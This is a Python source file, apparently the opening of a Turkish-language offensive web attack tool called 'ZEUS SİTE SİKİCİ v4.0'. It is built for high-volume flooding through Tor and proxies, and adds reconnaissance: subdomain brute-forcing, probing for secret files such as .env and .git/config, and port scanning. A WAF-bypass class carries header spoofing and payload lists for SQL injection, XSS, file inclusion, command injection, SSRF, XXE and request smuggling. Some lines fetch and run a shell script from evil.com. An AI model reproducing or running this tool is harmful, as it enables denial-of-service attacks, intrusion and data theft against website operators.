#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                                                                              ║
║   ZEUS SİTE SİKİCİ v4.0           ║
║                                                                              ║
║   @zeus_ill3gal | @Utanmazsiniz                                    ║
║   2026 Edition • CLI • 85+ Attack Vectors • Advanced WAF Bypass              ║
║                                                                              ║
║   ⚠️  SORUMLULUK KULLANICIDADIR                             ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import os
import sys
import time
import json
import math
import random
import string
import socket
import struct
import ssl
import re
import base64
import hashlib
import hmac
import uuid
import queue
import signal
import threading
import traceback
import ipaddress
import subprocess
import platform
import webbrowser
import datetime
import urllib.request
import urllib.parse
import urllib.error
import http.client
import http.cookiejar
import select
import errno
import binascii
import zlib
import gzip
import itertools
from datetime import datetime as dt
from datetime import timedelta
from collections import defaultdict, deque, Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
from contextlib import contextmanager
from urllib.parse import urlparse, urljoin, quote, unquote, urlencode, parse_qs
from threading import Lock, RLock, Event, Semaphore

# ============================================================
# OPSİYONEL MODÜLLER
# ============================================================
try:
    import requests
    REQUESTS_OK = True
except ImportError:
    REQUESTS_OK = False
    requests = None

try:
    import dns.resolver
    DNSPY_OK = True
except ImportError:
    DNSPY_OK = False

try:
    from fake_useragent import UserAgent
    FAKE_UA_OK = True
except ImportError:
    FAKE_UA_OK = False

try:
    import httpx
    HTTPX_OK = True
except ImportError:
    HTTPX_OK = False

try:
    import h2.connection
    import h2.config
    import h2.events
    H2_OK = True
except ImportError:
    H2_OK = False

try:
    import h11
    H11_OK = True
except ImportError:
    H11_OK = False

try:
    import socks
    SOCKS_OK = True
except ImportError:
    SOCKS_OK = False

try:
    import stem
    import stem.process
    STEM_OK = True
except ImportError:
    STEM_OK = False

try:
    from OpenSSL import SSL as OpenSSL_SSL
    OPENSSL_OK = True
except ImportError:
    OPENSSL_OK = False

# ============================================================
# RENKLER & SABİTLER
# ============================================================
class R:
    KIRMIZI = "\033[1;91m"
    YESIL   = "\033[1;92m"
    SARI    = "\033[1;93m"
    MAVI    = "\033[1;94m"
    MOR     = "\033[1;95m"
    CYAN    = "\033[1;96m"
    BEYAZ   = "\033[1;97m"
    GRI     = "\033[0;90m"
    SIFIRLA = "\033[0m"
    KALIN   = "\033[1m"
    ALT     = "\033[4m"
    TERS    = "\033[7m"

VERSION = "4.0"
CODENAME = "TITAN"
BUILD_DATE = "2026-01-15"

# ============================================================
# GLOBAL KONFIGÜRASYON
# ============================================================
class Config:
    HEDEF_IP = ""
    HEDEF_PORT = None
    HEDEFLER = []
    HEDEF_HOSTNAME = ""
    HEDEF_LISTESI = []

    THREAD = 2500
    SURE = 0
    PAKET_BOYUT = 102400
    DURDUR = False
    BASLANGIC_ZAMANI = 0

    TUM_SAYFALAR = []
    PORT_LIST = []
    SUBDOMAINLER = []
    DNS_KAYITLARI = {}
    SAYFA_KESIF = True
    PORT_KESIF = True
    SUBDOMAIN_KESIF = True
    BANNER_GRAB = True

    USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0"
    HTTP_PATH = "/"
    HTTP_METHOD = "GET"
    COOKIE = ""
    HEADERS = {}
    USE_SSL = False
    SSL = False
    HTTP2 = False
    HTTP3 = False
    FOLLOW_REDIRECT = False

    SALDIRI_TIP = "ALL"
    ADAPTIVE = True
    MAX_RATE = 100000
    RATE_WINDOW = 1.0
    IP_ROTATION = True
    PROXY_LIST = []
    PROXY_USE = False
    TOR_USE = False
    TOR_PROXY = ("127.0.0.1", 9050)

    WAF_BYPASS = True
    WAF_LEVEL = 3
    WAF_PAYLOADS = []
    TLS_FINGERPRINT = True
    RANDOM_HEADERS = True
    RANDOM_PATH = True
    CASE_SWITCH = True
    CHUNK_SPLIT = True
    HTTP_SMUGGLING = True

    REPORT_DIR = "reports"
    RAPOR_JSON = True
    RAPOR_HTML = True
    RAPOR_TXT = True
    RAPOR_CSV = True
    LOG_LEVEL = 2
    LIVE_LOG = True
    GUI_MODE = False

    KILL_SWITCH = False
    MAX_VERI_MB = 0
    MAX_TOPLAM_PAKET = 0
    SURE_LIMIT = 0

    DRY_RUN = False
    VERBOSE = False
    SAVE_CONFIG = True


# ============================================================
# İSTATİSTİK MOTORU
# ============================================================
class Stats:
    def __init__(self):
        self.toplam = 0
        self.basarili = 0
        self.basarisiz = 0
        self.veri = 0
        self.port_hit = 0
        self.sayfa_hit = 0
        self.waf_block = 0
        self.rate_limit = 0
        self.dns_hit = 0
        self.timeout = 0
        self.ssl_err = 0
        self.conn_err = 0
        self.baslangic = time.time()
        self.lock = RLock()
        self.durdur = False
        self.saldiri_istatistik = defaultdict(lambda: {"toplam": 0, "veri": 0, "basarisiz": 0})
        self.rate_deque = deque(maxlen=10000)
        self.anlik_hiz = 0
        self.peak_hiz = 0
        self.log_buffer = deque(maxlen=200)
        self.istatistik_gecmisi = deque(maxlen=300)

    def ekle(self, basarili=True, veri=0, saldiri="", tip="normal", hata=None):
        with self.lock:
            self.toplam += 1
            if basarili:
                self.basarili += 1
            else:
                self.basarisiz += 1
                if hata == "waf":
                    self.waf_block += 1
                elif hata == "rate":
                    self.rate_limit += 1
                elif hata == "timeout":
                    self.timeout += 1
                elif hata == "ssl":
                    self.ssl_err += 1
                elif hata == "conn":
                    self.conn_err += 1
            self.veri += veri
            if tip == "port" or "PORT" in saldiri.upper():
                self.port_hit += 1
            elif tip == "sayfa" or "HTTP" in saldiri.upper() or "SAYFA" in saldiri.upper():
                self.sayfa_hit += 1
            elif tip == "dns":
                self.dns_hit += 1
            if saldiri:
                self.saldiri_istatistik[saldiri]["toplam"] += 1
                self.saldiri_istatistik[saldiri]["veri"] += veri
                if not basarili:
                    self.saldiri_istatistik[saldiri]["basarisiz"] += 1
            self.rate_deque.append(time.time())

    def guncelle_anlik_hiz(self):
        with self.lock:
            simdi = time.time()
            while self.rate_deque and simdi - self.rate_deque[0] > Config.RATE_WINDOW:
                self.rate_deque.popleft()
            if Config.RATE_WINDOW > 0:
                self.anlik_hiz = len(self.rate_deque) / Config.RATE_WINDOW
            if self.anlik_hiz > self.peak_hiz:
                self.peak_hiz = self.anlik_hiz
            self.istatistik_gecmisi.append({
                "t": simdi,
                "hiz": self.anlik_hiz,
                "toplam": self.toplam,
                "veri": self.veri,
            })

    def sure(self):
        s = time.time() - self.baslangic
        return f"{int(s//3600):02d}:{int((s%3600)//60):02d}:{int(s%60):02d}"

    def hiz(self):
        s = time.time() - self.baslangic
        return self.toplam / s if s > 0 else 0

    def snapshot(self):
        with self.lock:
            return {
                "toplam": self.toplam,
                "basarili": self.basarili,
                "basarisiz": self.basarisiz,
                "veri": self.veri,
                "port_hit": self.port_hit,
                "sayfa_hit": self.sayfa_hit,
                "waf_block": self.waf_block,
                "rate_limit": self.rate_limit,
                "timeout": self.timeout,
                "ssl_err": self.ssl_err,
                "conn_err": self.conn_err,
                "dns_hit": self.dns_hit,
                "sure": self.sure(),
                "hiz": self.hiz(),
                "anlik_hiz": self.anlik_hiz,
                "peak_hiz": self.peak_hiz,
                "saldiri_istatistik": dict(self.saldiri_istatistik),
            }

    def sifirla(self):
        with self.lock:
            self.toplam = 0
            self.basarili = 0
            self.basarisiz = 0
            self.veri = 0
            self.port_hit = 0
            self.sayfa_hit = 0
            self.waf_block = 0
            self.rate_limit = 0
            self.dns_hit = 0
            self.timeout = 0
            self.ssl_err = 0
            self.conn_err = 0
            self.baslangic = time.time()
            self.saldiri_istatistik.clear()
            self.rate_deque.clear()
            self.anlik_hiz = 0
            self.peak_hiz = 0
            self.istatistik_gecmisi.clear()

stats = Stats()

# ============================================================
# YARDIMCI FONKSİYONLAR
# ============================================================
def rb(boyut):
    try:
        return os.urandom(boyut)
    except:
        return bytes(random.getrandbits(8) for _ in range(min(boyut, 4096)))

def ri():
    return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

def ri6():
    return ":".join(f"{random.randint(0,65535):x}" for _ in range(8))

def rh(n=16):
    return "".join(random.choice(string.hexdigits.lower()) for _ in range(n))

def rs(n=10):
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n))

def rz(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))

def rport():
    if Config.HEDEF_PORT:
        return Config.HEDEF_PORT
    return random.randint(1, 65535)

def boyut_format(b):
    if b < 1024:
        return f"{b} B"
    elif b < 1048576:
        return f"{b/1024:.2f} KB"
    elif b < 1073741824:
        return f"{b/1048576:.2f} MB"
    else:
        return f"{b/1073741824:.2f} GB"

def sure_format(s):
    return f"{int(s//3600):02d}:{int((s%3600)//60):02d}:{int(s%60):02d}"

def clear_screen():
    os.system('clear' if os.name == 'posix' else 'cls')

# ============================================================
# IP ÇÖZÜMLEME
# ============================================================
def ip_cozumle(hedef):
    hedef = hedef.strip()
    if hedef.startswith(("http://", "https://")):
        parts = hedef.split("://", 1)
        if len(parts) > 1:
            hedef = parts[1]
    if "/" in hedef:
        hedef = hedef.split("/")[0]
    port = None
    if hedef.startswith("["):
        match = re.match(r'^\[([^\]]+)\](?::(\d+))?$', hedef)
        if match:
            ip = match.group(1)
            if match.group(2):
                port = int(match.group(2))
            return ip, port
    if ":" in hedef and hedef.count(":") > 1:
        try:
            ipaddress.IPv6Address(hedef)
            return hedef, None
        except:
            pass
    if ":" in hedef:
        parts = hedef.rsplit(":", 1)
        if len(parts) == 2 and parts[1].isdigit():
            ip = parts[0]
            port = int(parts[1])
            if port < 1 or port > 65535:
                port = None
            try:
                ipaddress.IPv4Address(ip)
                return ip, port
            except:
                try:
                    resolved = socket.gethostbyname(ip)
                    return resolved, port
                except:
                    return None, None
    try:
        ipaddress.IPv4Address(hedef)
        return hedef, None
    except:
        try:
            ipaddress.IPv6Address(hedef)
            return hedef, None
        except:
            try:
                resolved = socket.gethostbyname(hedef)
                return resolved, None
            except:
                return None, None


# ============================================================
# DNS ÇÖZÜMLEYİCİ
# ============================================================
class DNSResolver:
    DOH_URLS = [
        "https://cloudflare-dns.com/dns-query",
        "https://dns.google/dns-query",
        "https://dns.quad9.net/dns-query",
        "https://mozilla.cloudflare-dns.com/dns-query",
    ]

    KAYIT_TIPLERI = ["A", "AAAA", "MX", "NS", "TXT", "CNAME", "SOA", "CAA", "SRV", "PTR"]

    @staticmethod
    def cozumle_doh(hostname, tip="A", timeout=5):
        if not REQUESTS_OK:
            return None
        try:
            url = random.choice(DNSResolver.DOH_URLS)
            r = requests.get(
                url,
                params={"name": hostname, "type": tip},
                headers={"Accept": "application/dns-json"},
                timeout=timeout,
                verify=False,
            )
            data = r.json()
            if "Answer" in data:
                return [a.get("data") for a in data["Answer"]]
        except:
            pass
        return None

    @staticmethod
    def cozumle(hostname):
        try:
            return socket.gethostbyname_ex(hostname)
        except:
            pass
        return DNSResolver.cozumle_doh(hostname)

    @staticmethod
    def tum_kayitlar(hostname):
        sonuc = {}
        for tip in DNSResolver.KAYIT_TIPLERI:
            try:
                if DNSPY_OK:
                    answers = dns.resolver.resolve(hostname, tip, lifetime=3)
                    sonuc[tip] = [str(a) for a in answers]
                else:
                    if tip in ("A", "AAAA", "MX", "TXT", "NS", "CNAME"):
                        sonuc[tip] = DNSResolver.cozumle_doh(hostname, tip) or []
            except:
                pass
        return sonuc

    @staticmethod
    def subdomain_bul(domain, kelimeler=None, callback=None):
        if kelimeler is None:
            kelimeler = [
                "www", "mail", "ftp", "admin", "api", "dev", "test", "staging",
                "blog", "shop", "store", "app", "m", "mobile", "cdn", "media",
                "static", "img", "images", "assets", "support", "help", "docs",
                "wiki", "forum", "community", "portal", "login", "auth", "sso",
                "dashboard", "panel", "cpanel", "webmail", "smtp", "pop", "imap",
                "vpn", "remote", "ssh", "git", "gitlab", "jenkins", "ci", "build",
                "monitor", "status", "grafana", "prometheus", "kibana", "elastic",
                "db", "mysql", "postgres", "redis", "mongo", "cache", "queue",
                "cdn1", "cdn2", "edge", "origin", "proxy", "gateway", "lb",
                "ns1", "ns2", "ns3", "dns1", "dns2", "mx1", "mx2", "smtp1",
                "backup", "old", "new", "beta", "alpha", "sandbox", "demo",
                "internal", "intranet", "private", "secure", "ssl", "vpn1",
                "files", "file", "upload", "download", "share", "storage",
            ]
        bulunan = []
        lock = Lock()
        def test(kelime):
            alt = f"{kelime}.{domain}"
            try:
                ip = socket.gethostbyname(alt)
                with lock:
                    bulunan.append((alt, ip))
                if callback:
                    callback(alt, ip)
            except:
                pass
        with ThreadPoolExecutor(max_workers=100) as ex:
            list(ex.map(test, kelimeler))
        return bulunan

    @staticmethod
    def reverse_lookup(ip):
        try:
            return socket.gethostbyaddr(ip)
        except:
            return None


# ============================================================
# SAYFA KEŞİF
# ============================================================
class SayfaKesif:
    YAYGIN_YOLLAR = [
        "/", "/index.html", "/index.php", "/index.asp", "/index.aspx", "/index.jsp",
        "/home", "/about", "/contact", "/login", "/register", "/admin",
        "/dashboard", "/profile", "/user", "/account", "/api", "/api/v1", "/api/v2",
        "/api/v3", "/api/users", "/api/data", "/api/login", "/api/register",
        "/api/token", "/api/auth", "/wp-admin", "/wp-login.php", "/wp-content",
        "/wp-json", "/wp-includes", "/xmlrpc.php", "/wp-cron.php", "/wp-config.php",
        "/robots.txt", "/sitemap.xml", "/.env", "/.env.local", "/.env.prod",
        "/.git/config", "/.git/HEAD", "/config.php", "/config.json", "/config.yml",
        "/backup", "/backup.zip", "/backup.tar.gz", "/db.sql", "/dump.sql",
        "/phpmyadmin", "/pma", "/mysql", "/adminer", "/adminer.php",
        "/cpanel", "/whm", "/webmail", "/roundcube", "/squirrelmail",
        "/server-status", "/server-info", "/.htaccess", "/.htpasswd",
        "/search", "/news", "/blog", "/posts", "/articles", "/products",
        "/services", "/solutions", "/pricing", "/plans", "/checkout", "/cart",
        "/upload", "/uploads", "/download", "/downloads", "/files", "/media",
        "/images", "/img", "/css", "/js", "/assets", "/static", "/fonts",
        "/forum", "/community", "/support", "/help", "/faq", "/terms", "/privacy",
        "/careers", "/jobs", "/team", "/press", "/feed", "/rss",
        "/health", "/healthz", "/status", "/ping", "/version", "/info",
        "/test", "/dev", "/staging", "/sandbox", "/demo", "/example",
        "/graphql", "/graphiql", "/playground", "/swagger", "/swagger-ui",
        "/api-docs", "/docs", "/redoc", "/openapi.json", "/swagger.json",
        "/metrics", "/prometheus", "/grafana", "/kibana", "/elasticsearch",
        "/actuator", "/actuator/health", "/actuator/env", "/actuator/heapdump",
        "/console", "/manager", "/manager/html", "/host-manager",
        "/shell.php", "/cmd.php", "/exec.php", "/eval.php", "/include.php",
        "/etc/passwd", "/proc/self/environ", "/.well-known/security.txt",
        "/.well-known/acme-challenge", "/cgi-bin/", "/cgi-bin/test.cgi",
    ]

    @staticmethod
    def kesfet(base_url, callback=None):
        if not REQUESTS_OK:
            return [base_url]
        bulunan = set([base_url])
        try:
            headers = {"User-Agent": Config.USER_AGENT}
            r = requests.get(base_url, headers=headers, timeout=10, verify=False)
            html = r.text
            linkler = re.findall(r'href=["\']([^"\']+)["\']', html)
            linkler += re.findall(r'action=["\']([^"\']+)["\']', html)
            linkler += re.findall(r'src=["\']([^"\']+)["\']', html)
            linkler += re.findall(r'url\(["\']?([^"\')]+)["\']?\)', html)
            linkler += re.findall(r'["\'](/[a-zA-Z0-9_\-./?=&%]+)["\']', html)
            parsed_base = urlparse(base_url)
            for link in linkler:
                try:
                    tam = urljoin(base_url, link)
                    parsed = urlparse(tam)
                    if parsed.netloc == parsed_base.netloc and parsed.path:
                        bulunan.add(tam)
                except:
                    pass
            js_files = re.findall(r'src=["\']([^"\']+\.js[^"\']*)["\']', html)
            for script in js_files[:5]:
                try:
                    js_url = urljoin(base_url, script)
                    js_r = requests.get(js_url, headers=headers, timeout=5, verify=False)
                    for m in re.findall(r'["\'](/[a-zA-Z0-9_\-./?=&%]+)["\']', js_r.text):
                        bulunan.add(urljoin(base_url, m))
                except:
                    pass
        except:
            pass

        parsed_base = urlparse(base_url)
        base = f"{parsed_base.scheme}://{parsed_base.netloc}"
        for yol in SayfaKesif.YAYGIN_YOLLAR:
            bulunan.add(base + yol)

        gecerli = []
        lock = Lock()
        def test(url):
            try:
                r = requests.head(url, headers={"User-Agent": Config.USER_AGENT},
                                  timeout=3, verify=False, allow_redirects=False)
                if r.status_code < 500:
                    with lock:
                        gecerli.append((url, r.status_code))
                    if callback:
                        callback(url, r.status_code)
            except:
                pass
        with ThreadPoolExecutor(max_workers=100) as ex:
            list(ex.map(test, bulunan))
        return [u for u, _ in gecerli] if gecerli else list(bulunan)[:100]


# ============================================================
# PORT KEŞİF
# ============================================================
class PortKesif:
    YAYGIN = [
        20, 21, 22, 23, 25, 53, 67, 68, 69, 80, 88, 110, 111, 123, 135,
        137, 138, 139, 143, 161, 162, 389, 443, 445, 465, 500, 512, 513,
        514, 515, 548, 554, 587, 631, 636, 873, 902, 989, 990, 993, 995,
        1025, 1080, 1194, 1241, 1337, 1352, 1433, 1434, 1521, 1701, 1723,
        1755, 1812, 1813, 1863, 1900, 2000, 2049, 2082, 2083, 2086, 2087,
        2095, 2096, 2181, 2222, 2375, 2376, 2483, 2484, 3000, 3128, 3260,
        3306, 3389, 3690, 4000, 4369, 4443, 4444, 4505, 4506, 5000, 5001,
        5060, 5061, 5222, 5269, 5353, 5432, 5500, 5555, 5601, 5672, 5683,
        5900, 5938, 5984, 5985, 5986, 6000, 6379, 6443, 6666, 6667, 7000,
        7001, 7002, 7070, 7077, 7443, 7474, 7547, 7777, 8000, 8001, 8008,
        8009, 8010, 8042, 8069, 8080, 8081, 8082, 8083, 8084, 8085, 8086,
        8087, 8088, 8089, 8090, 8091, 8092, 8093, 8094, 8095, 8096, 8097,
        8098, 8099, 8100, 8118, 8123, 8161, 8180, 8200, 8222, 8243, 8280,
        8332, 8333, 8400, 8443, 8444, 8500, 8529, 8555, 8649, 8686, 8834,
        8880, 8888, 8889, 8920, 8983, 9000, 9001, 9002, 9003, 9042, 9050,
        9060, 9080, 9090, 9091, 9092, 9100, 9160, 9200, 9300, 9418, 9443,
        9500, 9600, 9800, 9876, 9999, 10000, 10001, 10250, 10255, 10256,
        11211, 11371, 15672, 16379, 27017, 27018, 27019, 28017, 50000,
        50030, 50060, 50070, 50075, 50090, 51111, 55555, 61616,
    ]

    BANNER_PROBLARI = {
        21: b"", 22: b"", 25: b"EHLO test\r\n", 80: b"HEAD / HTTP/1.0\r\n\r\n",
        110: b"", 143: b"", 443: b"", 3306: b"", 5432: b"", 6379: b"INFO\r\n",
        11211: b"stats\r\n", 27017: b"",
    }

    @staticmethod
    def tara(host, port_list=None, timeout=0.3, max_workers=200, callback=None):
        if port_list is None:
            port_list = PortKesif.YAYGIN
        acik = []
        lock = Lock()
        def _tara(port):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(timeout)
                if s.connect_ex((host, port)) == 0:
                    with lock:
                        acik.append(port)
                    if callback:
                        callback(port)
                s.close()
            except:
                pass
        with ThreadPoolExecutor(max_workers=max_workers) as ex:
            list(ex.map(_tara, port_list))
        acik.sort()
        return acik

    @staticmethod
    def banner_al(host, port, timeout=2):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            s.connect((host, port))
            probe = PortKesif.BANNER_PROBLARI.get(port, b"\r\n")
            if probe:
                try:
                    s.send(probe)
                except:
                    pass
            try:
                banner = s.recv(4096).decode("utf-8", errors="ignore").strip()
            except:
                banner = ""
            s.close()
            return banner
        except:
            return ""


# ============================================================
# TLS FINGERPRINT RANDOMIZER
# ============================================================
class TLSRandomizer:
    CIPHERS = [
        "ECDHE-ECDSA-AES128-GCM-SHA256",
        "ECDHE-RSA-AES128-GCM-SHA256",
        "ECDHE-ECDSA-AES256-GCM-SHA384",
        "ECDHE-RSA-AES256-GCM-SHA384",
        "ECDHE-ECDSA-CHACHA20-POLY1305",
        "ECDHE-RSA-CHACHA20-POLY1305",
        "DHE-RSA-AES128-GCM-SHA256",
        "DHE-RSA-AES256-GCM-SHA384",
        "AES128-GCM-SHA256",
        "AES256-GCM-SHA384",
        "AES128-SHA",
        "AES256-SHA",
        "DES-CBC3-SHA",
        "ECDHE-ECDSA-AES128-SHA",
        "ECDHE-RSA-AES128-SHA",
    ]

    TLS_VERSIONS = [
        ssl.TLSVersion.TLSv1_2,
        ssl.TLSVersion.TLSv1_3,
    ]

    @staticmethod
    def context_olustur():
        try:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            try:
                ciphers = random.sample(TLSRandomizer.CIPHERS,
                                       k=random.randint(3, len(TLSRandomizer.CIPHERS)))
                ctx.set_ciphers(":".join(ciphers))
            except:
                pass
            try:
                ctx.minimum_version = random.choice(TLSRandomizer.TLS_VERSIONS)
            except:
                pass
            try:
                ctx.options |= ssl.OP_NO_COMPRESSION
            except:
                pass
            try:
                ctx.options |= ssl.OP_NO_TICKET
            except:
                pass
            return ctx
        except Exception:
            return ssl._create_unverified_context()

    @staticmethod
    def ja3_fingerprint_olustur():
        ciphers = ",".join(str(random.randint(0, 65535)) for _ in range(15))
        extensions = ",".join(str(random.randint(0, 65535)) for _ in range(10))
        return f"{random.randint(0,65535)},{ciphers},{extensions}"


# ============================================================
# WAF BYPASS MOTORU
# ============================================================
class WAFBypass:
    USER_AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
        "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
        "Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
        "curl/8.5.0",
        "Wget/1.21.4",
        "python-requests/2.31.0",
        "Go-http-client/2.0",
    ]

    XFF_HEADERS = [
        "X-Forwarded-For", "X-Real-IP", "X-Originating-IP", "X-Remote-IP",
        "X-Remote-Addr", "X-Client-IP", "X-Host", "X-Forwarded-Host",
        "X-Forwarded-Server", "Forwarded", "Client-IP", "True-Client-IP",
        "CF-Connecting-IP", "Fastly-Client-IP", "X-Cluster-Client-IP",
        "X-ProxyUser-Ip", "X-Original-URL", "X-Rewrite-URL", "X-Original-URL",
        "X-Forwarded-Prefix", "X-Forwarded-Proto", "X-Forwarded-Port",
        "X-Forwarded-Scheme", "X-Url-Scheme", "Front-End-Https",
    ]

    ENCODINGS = ["url", "double_url", "hex", "unicode", "base64", "mixed", "html", "utf7"]

    SQLI_PAYLOADS = [
        "' OR '1'='1", "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*",
        "admin'--", "admin' #", "admin'/*", "' UNION SELECT NULL--",
        "' UNION SELECT 1,2,3--", "'; DROP TABLE users--",
        "' AND SLEEP(5)--", "' AND 1=1--", "' AND 1=2--",
        "1' AND '1'='1", "1' AND '1'='2", "1' OR '1'='1",
        "' WAITFOR DELAY '0:0:5'--", "' OR pg_sleep(5)--",
        "' OR benchmark(10000000,MD5(1))--",
        "' AND extractvalue(1,concat(0x7e,version()))--",
        "' AND updatexml(1,concat(0x7e,version()),1)--",
    ]

    XSS_PAYLOADS = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<body onload=alert(1)>",
        "<iframe src=javascript:alert(1)>",
        "javascript:alert(1)",
        "<script>alert(document.domain)</script>",
        "<img src=\"x\" onerror=\"alert('XSS')\">",
        "<svg/onload=alert('XSS')>",
        "<details open ontoggle=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<audio src=x onerror=alert(1)>",
        "<input autofocus onfocus=alert(1)>",
        "<select autofocus onfocus=alert(1)>",
        "<textarea autofocus onfocus=alert(1)>",
        "<keygen autofocus onfocus=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<template><script>alert(1)</script></template>",
    ]

    LFI_PAYLOADS = [
        "../../../../etc/passwd",
        "../../../../etc/shadow",
        "../../../../etc/hosts",
        "../../../../proc/self/environ",
        "../../../../var/log/apache2/access.log",
        "../../../../var/log/nginx/access.log",
        "../../../../var/log/auth.log",
        "..\\..\\..\\..\\windows\\win.ini",
        "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "....//....//....//etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "..%252f..%252f..%252f..%252fetc%252fpasswd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=convert.base64-encode/resource=config.php",
        "file:///etc/passwd",
        "expect://id",
        "data://text/plain,<?php phpinfo(); ?>",
    ]

    RCE_PAYLOADS = [
        ";id", "|id", "`id`", "$(id)", "&&id", "||id",
        ";cat /etc/passwd", "|cat /etc/passwd",
        "$(cat /etc/passwd)", "`cat /etc/passwd`",
        ";whoami", "|whoami", "$(whoami)",
        ";uname -a", "|uname -a",
        ";ls -la", "|ls -la",
        ";curl http://evil.com/shell.sh | sh",
        ";wget http://evil.com/shell.sh -O- | sh",
    ]

    SSRF_PAYLOADS = [
        "http://127.0.0.1/admin",
        "http://localhost/admin",
        "http://[::1]/admin",
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "file:///etc/passwd",
        "dict://127.0.0.1:6379/",
        "gopher://127.0.0.1:6379/_INFO",
    ]

    XXE_PAYLOADS = [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/xxe">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/xxe.dtd">%xxe;]><foo/>',
    ]

    PATH_TRAVERSAL_VARIANTS = [
        "..;/", "..%3b/", ".%2e/", "%2e./", "..%2f", "%2e%2e%2f",
        "....//", "..;/..;/", "%252e%252e/", "%c0%ae%c0%ae/",
        "..%5c", "%2e%2e%5c", "..%c0%af", "..%c1%9c",
        "/..%2f", "/..%5c", "..%00/", "..%0d%0a/",
        "..../", "..../..../", ".././", "./../",
    ]

    CHUNKED_BYPASS_PATHS = [
        "/index.html%20", "/index.html%00", "/index.html%0d%0a",
        "/index.html?", "/index.html#", "/index.html;", "/index.html/.",
        "/index.html%09", "/index.html%0a", "/index.html%0b",
    ]

    SMUGGLING_PAYLOADS = [
        "POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG",
        "POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 0\r\nTransfer-Encoding: chunked\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n",
        "GET / HTTP/1.1\r\nHost: target\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin",
    ]

    @staticmethod
    def rastgele_ua():
        if FAKE_UA_OK:
            try:
                return UserAgent().random
            except:
                pass
        return random.choice(WAFBypass.USER_AGENTS)

    @staticmethod
    def bypass_headers():
        headers = {
            "User-Agent": WAFBypass.rastgele_ua(),
            "Accept": random.choice([
                "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "application/json, text/plain, */*",
                "*/*",
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            ]),
            "Accept-Language": random.choice([
                "en-US,en;q=0.9", "tr-TR,tr;q=0.9,en;q=0.8",
                "de-DE,de;q=0.9", "fr-FR,fr;q=0.9", "ru-RU,ru;q=0.9",
                "es-ES,es;q=0.9", "zh-CN,zh;q=0.9", "ja-JP,ja;q=0.9",
            ]),
            "Accept-Encoding": random.choice(["gzip, deflate, br", "gzip, deflate", "identity", "gzip, deflate, br, zstd"]),
            "Connection": random.choice(["keep-alive", "close"]),
            "Cache-Control": random.choice(["no-cache", "no-store", "max-age=0"]),
            "Pragma": "no-cache",
            "DNT": "1",
            "Upgrade-Insecure-Requests": "1",
        }
        for _ in range(random.randint(1, 3)):
            h = random.choice(WAFBypass.XFF_HEADERS)
            headers[h] = random.choice([ri(), ri6(), "127.0.0.1", "localhost", "::1", "10.0.0.1"])
        if Config.WAF_LEVEL >= 3:
            headers["X-Originating-IP"] = f"[{ri()}]"
            headers["X-Remote-IP"] = ri()
            headers["X-Remote-Addr"] = ri()
